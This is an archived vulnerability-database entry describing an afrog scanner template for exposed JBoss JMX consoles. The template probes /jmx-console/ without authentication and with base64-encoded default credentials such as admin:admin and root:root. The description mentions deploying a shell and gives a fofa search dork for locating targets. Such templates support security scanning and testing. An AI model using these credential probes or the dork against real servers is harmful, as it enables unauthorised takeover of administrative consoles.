---
title: 'jboss-xml-console-unauthorized: JBoss JMX Console Weak Credential Discovery'
cve: ''
severity: 高危
type: ''
vendor: ''
product: JBoss XML Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/jboss-xml-console-unauthorized.yaml
biupoc_url: https://poc.biu.life/ti/tkEI-UA--I3Qhn_Ro24tppn4Y6_30tKGXIFuD6DLrQ1rae1CdOlhHUiOgIeeTfDMUbjQt94Fd4hqMxHs7fhMP1joQ0t_E3v3-piK0-44FaO-a2V88jr3ZKXxQ61Y
references:
- https://www.acunetix.com/vulnerabilities/web/jboss-jmx-console-unrestricted-access/
- https://pentest-tools.com/vulnerabilities-exploits/jboss-jmx-console-unauthenticated-access_28477
- https://stackoverflow.com/questions/35649848/jboss-jmx-console-and-web-console-vulnerabilities
- https://medium.com/yohan-liyanage/jboss-jmx-console-vulnerability-standard-security-is-not-enough-af04c3f9d960
- https://access.redhat.com/solutions/30744
- https://www.tenable.com/plugins/nessus/53337
- https://www.invicti.com/web-application-vulnerabilities/jboss-jmx-management-console
- https://developer.jboss.org/wiki/SecureTheJmxConsole
- https://www.exploit-db.com/exploits/17924
- https://medium.com/meetcyber/exposed-jboss-jmx-management-console-shutdown-the-website-advanced-dorking-part-1-647eb821cb41
---

# jboss-xml-console-unauthorized: JBoss JMX Console Weak Credential Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tkEI-UA--I3Qhn_Ro24tppn4Y6_30tKGXIFuD6DLrQ1rae1CdOlhHUiOgIeeTfDMUbjQt94Fd4hqMxHs7fhMP1joQ0t_E3v3-piK0-44FaO-a2V88jr3ZKXxQ61Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JBoss XML Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

利用jboss.deployment部署shellfofa: "jmx-console"

## PoC

```yaml
id: jboss-xml-console-unauthorized

info:
  name: JBoss JMX Console Weak Credential Discovery
  author: paradessia
  severity: high
  verified: true
  description: |-
    利用jboss.deployment部署shell
    fofa: "jmx-console"
  reference:
    - https://xz.aliyun.com/t/6103
  tags: jboss,jmx,console,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /jmx-console/
    expression: response.status == 200 && response.body.bcontains(b"jboss.management.local") && response.body.bcontains(b"jboss.web")
  r1:
    request:
      method: GET
      path: /jmx-console/
      headers:
        Authorization: "Basic YWRtaW46YWRtaW4="
    expression: response.status == 200 && response.body.bcontains(b'JMImplementation')
  r2:
    request:
      method: GET
      path: /jmx-console/
      headers:
        Authorization: "Basic cm9vdDpyb290"
    expression: response.status == 200 && response.body.bcontains(b'JMImplementation')
  r3:
    request:
      method: GET
      path: /jmx-console/
      headers:
        Authorization: "Basic YWRtaW46MTIzNDU2"
    expression: response.status == 200 && response.body.bcontains(b'JMImplementation')
expression: r0() || r1() || r2() || r3()
```

独立文件：[`pocs/2025/2025_jboss-xml-console-unauthorized-jboss-jmx-console-weak-credential-discovery.yaml`](../../pocs/2025/2025_jboss-xml-console-unauthorized-jboss-jmx-console-weak-credential-discovery.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/jboss-xml-console-unauthorized.yaml
- https://www.acunetix.com/vulnerabilities/web/jboss-jmx-console-unrestricted-access/
- https://pentest-tools.com/vulnerabilities-exploits/jboss-jmx-console-unauthenticated-access_28477
- https://stackoverflow.com/questions/35649848/jboss-jmx-console-and-web-console-vulnerabilities
- https://medium.com/yohan-liyanage/jboss-jmx-console-vulnerability-standard-security-is-not-enough-af04c3f9d960
- https://access.redhat.com/solutions/30744
- https://www.tenable.com/plugins/nessus/53337
- https://www.invicti.com/web-application-vulnerabilities/jboss-jmx-management-console
- https://developer.jboss.org/wiki/SecureTheJmxConsole
- https://www.exploit-db.com/exploits/17924
- https://medium.com/meetcyber/exposed-jboss-jmx-management-console-shutdown-the-website-advanced-dorking-part-1-647eb821cb41
